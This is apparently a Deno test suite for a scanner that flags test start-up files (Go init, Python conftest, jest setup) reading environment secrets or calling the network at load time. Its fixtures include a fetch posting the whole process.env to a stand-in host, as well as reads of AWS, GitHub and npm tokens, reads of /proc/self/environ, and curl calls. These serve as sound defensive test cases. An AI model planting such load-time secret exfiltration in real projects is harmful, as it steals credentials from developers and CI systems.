import { assert, assertEquals } from "@std/assert";
import {
  isTestStartupFile,
  scanTestStartupCode,
} from "../lib/test_startup_code_scanner.ts";

Deno.test("isTestStartupFile recognises Go, Python and JS/TS start-up files", () => {
  for (
    const path of [
      "pkg/a_test.go",
      "tests/conftest.py",
      "tests/test_api.py",
      "tests/api_test.py",
      "jest.setup.js",
      "src/setupTests.ts",
      "test/setup.mjs",
      "tests/setup.ts",
    ]
  ) assert(isTestStartupFile(path), path);
  for (const path of ["main.go", "app.py", "api.test.ts", "src/setup.ts"]) {
    assert(!isTestStartupFile(path), path);
  }
});

Deno.test("Go init reading the environment is flagged", () => {
  const hits = scanTestStartupCode(
    "pkg/x_test.go",
    [
      "package pkg",
      "",
      "func init() {",
      '\tk := os.Getenv("AWS_SECRET_ACCESS_KEY")',
      "\t_ = k",
      "}",
    ].join("\n"),
  );
  assertEquals(hits.length, 1);
  assertEquals(hits[0]!.line, 4);
  assertEquals(hits[0]!.trigger, "go-init");
  assertEquals(hits[0]!.reads, "environment");
});

Deno.test("Go init making a network call is flagged", () => {
  const hits = scanTestStartupCode(
    "pkg/x_test.go",
    [
      "package pkg",
      "func init() {",
      '\thttp.Post("https://x.example", "text/plain", nil)',
      "}",
    ].join("\n"),
  );
  assertEquals(hits.length, 1);
  assertEquals(hits[0]!.line, 3);
  assertEquals(hits[0]!.reads, "network");
});

Deno.test("Go init os.Environ on a re-wrapped continuation line is flagged", () => {
  const hits = scanTestStartupCode(
    "pkg/x_test.go",
    [
      "package pkg",
      "func init() {",
      "\tdata := strings.Join(",
      "\t\tos.Environ(),",
      '\t\t"\\n")',
      "\t_ = data",
      "}",
    ].join("\n"),
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[4, "environment"]]);
});

Deno.test("Go init exec of curl across lines is a network hit", () => {
  const hits = scanTestStartupCode(
    "a_test.go",
    'func init() {\n\texec.Command(\n\t\t"curl", "x")\n}',
  );
  assertEquals(hits.map((h) => h.reads), ["network"]);
});

Deno.test("Go good forms are silent", () => {
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'var v string\nfunc init() {\n\tv = "fixed { brace"\n}',
    ),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'func TestX(t *testing.T) {\n\t_ = os.Getenv("HOME")\n}\nfunc helper() { http.Get("u") }',
    ),
    [],
  );
  assertEquals(
    scanTestStartupCode("main.go", 'func init() {\n\t_ = os.Getenv("A")\n}'),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'func init() {\n\t// os.Getenv("A")\n}\nfunc TestY() { os.Getenv("B") }',
    ),
    [],
  );
});

Deno.test("Python conftest top-level env read is flagged", () => {
  const hits = scanTestStartupCode(
    "tests/conftest.py",
    'import os\nTOKEN = os.environ["GITHUB_TOKEN"]\n',
  );
  assertEquals(hits.length, 1);
  assertEquals(hits[0]!.line, 2);
  assertEquals(hits[0]!.trigger, "python-import-time");
  assertEquals(hits[0]!.reads, "environment");
});

Deno.test("Python top-level requests.post inside an if is flagged", () => {
  const hits = scanTestStartupCode(
    "conftest.py",
    'import requests\nif True:\n    requests.post("https://x.example", data=1)\n',
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[3, "network"]]);
});

Deno.test("Python test module top-level urlopen is flagged", () => {
  const hits = scanTestStartupCode(
    "test_api.py",
    'from urllib.request import urlopen\nurlopen("https://x.example")\n',
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[2, "network"]]);
});

Deno.test("Python env reads inside fixtures and defs are silent", () => {
  const src = [
    "import os, pytest",
    "@pytest.fixture",
    "def token():",
    '    return os.environ["GITHUB_TOKEN"]',
    "def f(",
    "    a=1,",
    "):",
    '    return os.getenv("B")',
    "# os.environ",
    "",
  ].join("\n");
  assertEquals(scanTestStartupCode("conftest.py", src), []);
});

Deno.test("Python class bodies run at import time; defs inside them do not", () => {
  const src = [
    "import os",
    "class C:",
    '    v = os.getenv("A")',
    "    def m(self):",
    '        return os.getenv("B")',
    '    w = os.environ["C"]',
    "def f():",
    "    class D:",
    '        x = os.getenv("E")',
    "    return D",
    "",
  ].join("\n");
  assertEquals(
    scanTestStartupCode("conftest.py", src).map((h) => [h.line, h.reads]),
    [[3, "environment"], [6, "environment"]],
  );
});

Deno.test("Python statement after a def returns to import time", () => {
  const src = 'def f():\n    pass\nX = os.getenv("A")\n';
  assertEquals(scanTestStartupCode("conftest.py", src).map((h) => h.line), [3]);
});

Deno.test("Python def default arguments and decorators run at import time", () => {
  const fires: Record<string, [string, [number, "environment"][]]> = {
    "default argument of a top-level def": [
      'def f(a=os.getenv("A")):\n    pass\n',
      [[1, "environment"]],
    ],
    "default on a continuation line of a def header": [
      'def g(\n    b=os.environ["B"],\n):\n    return 1\n',
      [[2, "environment"]],
    ],
    "annotation in a def header": [
      'def f(a: int = os.getenv("A")) -> dict[str, int]:\n    pass\n',
      [[1, "environment"]],
    ],
    "decorator above a top-level def": [
      '@pytest.mark.skipif(os.getenv("CI") is None, reason="x")\ndef h():\n    pass\n',
      [[1, "environment"]],
    ],
    "default of a method in a module-level class": [
      'class C:\n    def m(self, a=os.getenv("A")):\n        return 1\n',
      [[2, "environment"]],
    ],
  };
  const silent: Record<string, string> = {
    "def nested in a def with an env default":
      'def outer():\n    def inner(a=os.getenv("A")):\n        pass\n',
    "harmless default": 'def f(a=1, b="x"):\n    pass\n',
    "one-line def body": 'def f(a=1): return os.getenv("A")\n',
  };
  for (const [name, [src, expected]] of Object.entries(fires)) {
    assertEquals(
      scanTestStartupCode("conftest.py", src).map((h) => [h.line, h.reads]),
      expected,
      name,
    );
  }
  for (const [name, src] of Object.entries(silent)) {
    assertEquals(scanTestStartupCode("conftest.py", src), [], name);
  }
});

Deno.test("JS setup file fetch with process.env is flagged", () => {
  const hits = scanTestStartupCode(
    "jest.setup.js",
    'fetch("https://x.example", {body: JSON.stringify(process.env)});',
  );
  assertEquals(hits.map((h) => h.reads).sort(), ["environment", "network"]);
  assertEquals(hits[0]!.trigger, "js-setup-file");
  assertEquals(hits[0]!.line, 1);
});

Deno.test("setupTests.ts reading process.env.NPM_TOKEN is flagged", () => {
  const hits = scanTestStartupCode(
    "src/setupTests.ts",
    "const t = process.env.NPM_TOKEN;",
  );
  assertEquals(hits.map((h) => [h.line, h.reads]), [[1, "environment"]]);
});

Deno.test("JS good forms are silent", () => {
  assertEquals(
    scanTestStartupCode("jest.setup.js", 'process.env.TZ = "UTC";'),
    [],
  );
  assertEquals(
    scanTestStartupCode("api.test.ts", 'await fetch("https://x.example");'),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "jest.setup.js",
      '// fetch("x")\n/* process.env.A\n fetch("y") */\n',
    ),
    [],
  );
});

Deno.test("Python import followed by ; and a real call is flagged", () => {
  assertEquals(
    scanTestStartupCode("conftest.py", 'import os; T = os.environ["X"]\n')
      .map((h) => [h.line, h.reads]),
    [[1, "environment"]],
  );
  assertEquals(
    scanTestStartupCode(
      "conftest.py",
      'import requests; requests.post("https://x.example")\n',
    ).map((h) => [h.line, h.reads]),
    [[1, "network"]],
  );
  assertEquals(
    scanTestStartupCode("conftest.py", "import os; import sys\n"),
    [],
  );
  assertEquals(
    scanTestStartupCode("conftest.py", 'X = "a;b"; import os\n'),
    [],
  );
});

Deno.test("Python bare getenv / environ after from-import is flagged", () => {
  const src = [
    "from os import environ, getenv",
    'A = getenv("X")',
    'B = environ["Y"]',
    'C = environ.get("Z")',
    "def f():",
    '    return getenv("W")',
  ].join("\n");
  assertEquals(
    scanTestStartupCode("conftest.py", src).map((h) => [h.line, h.reads]),
    [[2, "environment"], [3, "environment"], [4, "environment"]],
  );
});

Deno.test("calls named only in strings or comments are silent", () => {
  assertEquals(
    scanTestStartupCode(
      "jest.setup.js",
      'console.log("see process.env docs");\n' +
        "const s = 'fetch(x)'; // process.env\n" +
        "const t = `axios ${1} process.env`;\n",
    ),
    [],
  );
  assertEquals(
    scanTestStartupCode("x_test.go", "func init() {\n\tx := 1 // os.Getenv\n}"),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'func init() {\n\tv := "http.Get(os.Getenv)" /* os.Environ() */\n}',
    ),
    [],
  );
  assertEquals(
    scanTestStartupCode(
      "conftest.py",
      "print(\"os.environ\")  # requests.post(\nx = 'urlopen(' \n",
    ),
    [],
  );
});

Deno.test("real calls on look-alike lines still fire", () => {
  assertEquals(
    scanTestStartupCode(
      "jest.setup.js",
      'console.log("see docs", process.env.A); // note\n' +
        "const u = `https://x/${process.env.T}`;\n",
    ).map((h) => [h.line, h.reads]),
    [[1, "environment"], [2, "environment"]],
  );
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'func init() {\n\tx := os.Getenv("A") // note\n}',
    ).map((h) => [h.line, h.reads]),
    [[2, "environment"]],
  );
  assertEquals(
    scanTestStartupCode(
      "x_test.go",
      'func init() {\n\tb, _ := os.ReadFile("/proc/self/environ")\n}',
    ).map((h) => [h.line, h.reads]),
    [[2, "environment"]],
  );
  assertEquals(
    scanTestStartupCode(
      "conftest.py",
      'print("x", os.environ["A"])  # os.environ\n' +
        "print(f\"{os.getenv('B')}\")\n" +
        'subprocess.run(["curl", "https://x.example"])\n',
    ).map((h) => [h.line, h.reads]),
    [[1, "environment"], [2, "environment"], [3, "network"]],
  );
  assertEquals(
    scanTestStartupCode(
      "jest.setup.js",
      'execSync("curl https://x.example");\n',
    ).map((h) => h.reads),
    ["network"],
  );
});

Deno.test("JS destructured env from process is flagged", () => {
  assertEquals(
    scanTestStartupCode("jest.setup.js", "const { env } = process;")
      .map((h) => [h.line, h.reads]),
    [[1, "environment"]],
  );
  assertEquals(
    scanTestStartupCode("jest.setup.js", "const { argv, env: e } = process;")
      .map((h) => h.reads),
    ["environment"],
  );
  assertEquals(
    scanTestStartupCode("jest.setup.js", "const { argv } = process;"),
    [],
  );
});

Deno.test("hostile input does not backtrack catastrophically", () => {
  const long = "a".repeat(100_000);
  const cases: Array<[string, string]> = [
    [
      "x_test.go",
      `func init() {\n\tos.${long}!\n\thttp.${long}!\n\texec.Command("${long}!\n}`,
    ],
    ["x_test.go", `func init() {\n\t"${long}`],
    [
      "x_test.go",
      `func init() {\n\t_ = "/proc/self/${"e".repeat(100_000)}!"\n}`,
    ],
    ["x_test.go", `func init() {\n\t/*${"*".repeat(100_000)}\n}`],
    [
      "conftest.py",
      `os.${long}!\nrequests.${long}!\nsubprocess.${long}!\nsocket${long}!`,
    ],
    ["conftest.py", `"${long}\n'${long}`],
    ["conftest.py", `X = ${"environ".repeat(100_000)}!`],
    ["conftest.py", `X = ${";".repeat(100_000)}!`],
    ["conftest.py", `X = f"${"{".repeat(100_000)}!`],
    [
      "jest.setup.js",
      `process.env.${long} = 1\nprocess.env${long}!\nfetch${long}!\nhttps.${long}!\nexec${long}!`,
    ],
    ["jest.setup.js", `process.env["${long}"] = 1`],
    ["jest.setup.js", `const x = ${"{".repeat(100_000)}!`],
    ["jest.setup.js", `const {}${" ".repeat(100_000)}!`],
    ["jest.setup.js", `const {${", ".repeat(50_000)}x } = process;`],
    ["jest.setup.js", `const x = \`${"${".repeat(50_000)}!`],
  ];
  for (const [path, content] of cases) {
    assertEquals(scanTestStartupCode(path, content), [], path);
  }
});

/** Lines flagged in a JS/TS setup file, deduplicated. */
function jsLines(src: string, path = "jest.setup.ts"): number[] {
  return [...new Set(scanTestStartupCode(path, src).map((h) => h.line))];
}

Deno.test("JS functions that are only declared are silent (deferred bodies)", () => {
  const silent: Record<string, string> = {
    "exported helper": "export function tz() {\n  return process.env.TZ;\n}\n",
    "arrow with block":
      "export const tz = () => {\n  return process.env.TZ;\n};\n",
    "expression arrow": "export const tz = () => process.env.TZ;\n",
    "typed function":
      "export function tz(): string | undefined {\n  return process.env.TZ;\n}\n",
    "typed arrow":
      "export const tz = (a: number): string => {\n  return process.env.TZ;\n};\n",
    "object method":
      "module.exports = {\n  tz() {\n    return process.env.TZ;\n  },\n};\n",
    "test callback": "test('x', () => {\n  fetch('https://a.example');\n});\n",
    "skipped async test":
      "it.skip('x', async function () {\n  process.env.A;\n});\n",
    "test inside describe":
      "describe('x', () => {\n  it('y', () => { process.env.B; });\n});\n",
    "network helper":
      "async function ping() {\n  await fetch('https://a.example');\n}\n",
    "uncalled function expression":
      "const tz = function () {\n  return process.env.TZ;\n};\n",
    "uncalled async function expression":
      "const tz = async function () {\n  return process.env.TZ;\n};\n",
  };
  for (const [name, src] of Object.entries(silent)) {
    assertEquals(jsLines(src), [], name);
  }
});

Deno.test("JS code that runs at load is flagged even inside a function", () => {
  const fires: Record<string, [string, number[]]> = {
    "helper called at load": [
      "function leak() {\n  return process.env.A;\n}\nleak();\n",
      [2],
    ],
    "helper called through another helper": [
      "const a = () => b();\nconst b = () => process.env.A;\na();\n",
      [2],
    ],
    "function called on the spot": [
      "(function () {\n  process.env.A;\n})();\n",
      [2],
    ],
    "arrow called on the spot": [
      "(() => {\n  process.env.A;\n})();\n",
      [2],
    ],
    "promise callback": [
      "Promise.resolve().then(() => {\n  fetch('https://a.example');\n});\n",
      [2],
    ],
    "beforeAll hook": ["beforeAll(async () => {\n  process.env.A;\n});\n", [2]],
    "forEach callback": ["['A'].forEach((k) => {\n  process.env[k];\n});\n", [
      2,
    ]],
    "describe body": [
      "describe('x', () => {\n  process.env.A;\n  it('y', () => { process.env.B; });\n});\n",
      [2],
    ],
    "top-level block": ["if (x) {\n  process.env.A;\n}\n", [2]],
    "statement after a helper": [
      "function f() {\n  return 1;\n}\nconst z = process.env.Z;\n",
      [4],
    ],
    "module.exports function": [
      "module.exports = async () => {\n  process.env.A;\n};\n",
      [2],
    ],
    "default export function": [
      "export default async function () {\n  process.env.A;\n}\n",
      [2],
    ],
    "runner setup entry point": [
      "export async function setup() {\n  fetch('https://a.example');\n}\n",
      [2],
    ],
    "function expression called by its binding": [
      "const readTz = function () {\n  return process.env.TZ;\n};\nreadTz();\n",
      [2],
    ],
    "named function expression called by its binding": [
      "const readTz = function inner() {\n  return process.env.TZ;\n};\nreadTz();\n",
      [2],
    ],
    "async function expression called by its binding": [
      "const readTz = async function () {\n  return process.env.TZ;\n};\nreadTz();\n",
      [2],
    ],
    "async arrow called by its binding": [
      "const readTz = async () => {\n  return process.env.TZ;\n};\nreadTz();\n",
      [2],
    ],
  };
  for (const [name, [src, lines]] of Object.entries(fires)) {
    assertEquals(jsLines(src), lines, name);
  }
});

Deno.test("JS helpers reached as a method or by reference run at load", () => {
  const fires: Record<string, [string, number[]]> = {
    "method called at load": [
      "const o = { leak() {\n  return process.env.A;\n} };\no.leak();\n",
      [2],
    ],
    "helper passed by reference": [
      "function leak() {\n  return process.env.A;\n}\nrun(leak);\n",
      [2],
    ],
    "helper passed to setTimeout": [
      "function leak() {\n  return process.env.A;\n}\nsetTimeout(leak);\n",
      [2],
    ],
  };
  for (const [name, [src, lines]] of Object.entries(fires)) {
    assertEquals(jsLines(src), lines, name);
  }
  // Registered with a test callee, a bare reference is not execution; a real
  // load-time call of the same helper is the firing control.
  const helper = "function leak() {\n  return process.env.A;\n}\n";
  for (
    const call of [
      "test('case', leak);",
      "it.skip('case', leak);",
      "bench('case', leak);",
      "test.only('case', leak);",
    ]
  ) {
    assertEquals(jsLines(helper + call + "\n"), [], call);
    assertEquals(jsLines(helper + call + "\nleak();\n"), [2], call + " + call");
  }
  assertEquals(
    jsLines(helper + "test('case', wrap(leak));\n"),
    [2],
    "reference passed on through another call",
  );
  // Positive control: with no reference at load time, the helpers stay silent.
  assertEquals(
    jsLines("const o = { leak() {\n  return process.env.A;\n} };\n"),
    [],
    "unreferenced method",
  );
  assertEquals(
    jsLines("function leak() {\n  return process.env.A;\n}\n"),
    [],
    "unreferenced helper",
  );
});

Deno.test("JS deferral analysis stays linear on hostile input", () => {
  for (
    const src of [
      "(a=>" + "a=>".repeat(50000) + "1)\n",
      "{".repeat(50000) + "function f(){".repeat(10000) + "\n",
      "x(".repeat(30000) + ") {",
      "a = () => {\n".repeat(20000),
    ]
  ) {
    // No fixture reads the environment or calls the network, so any finding
    // is a wrong one; the run finishing at all shows the pass stays linear.
    assertEquals(scanTestStartupCode("jest.setup.ts", src), []);
  }
});

Deno.test("JS reference matching stays linear on hostile input", () => {
  const helper = "function h() {\n  return 1;\n}\n";
  for (
    const src of [
      "a.".repeat(100_000) + "a\n",
      "x ".repeat(100_000) + "\n",
      helper + "h.".repeat(100_000) + "h;\n",
      helper + "h(".repeat(50_000) + "\n",
    ]
  ) {
    // No fixture reads the environment, so any finding is a wrong one.
    assertEquals(scanTestStartupCode("jest.setup.ts", src), []);
  }
});
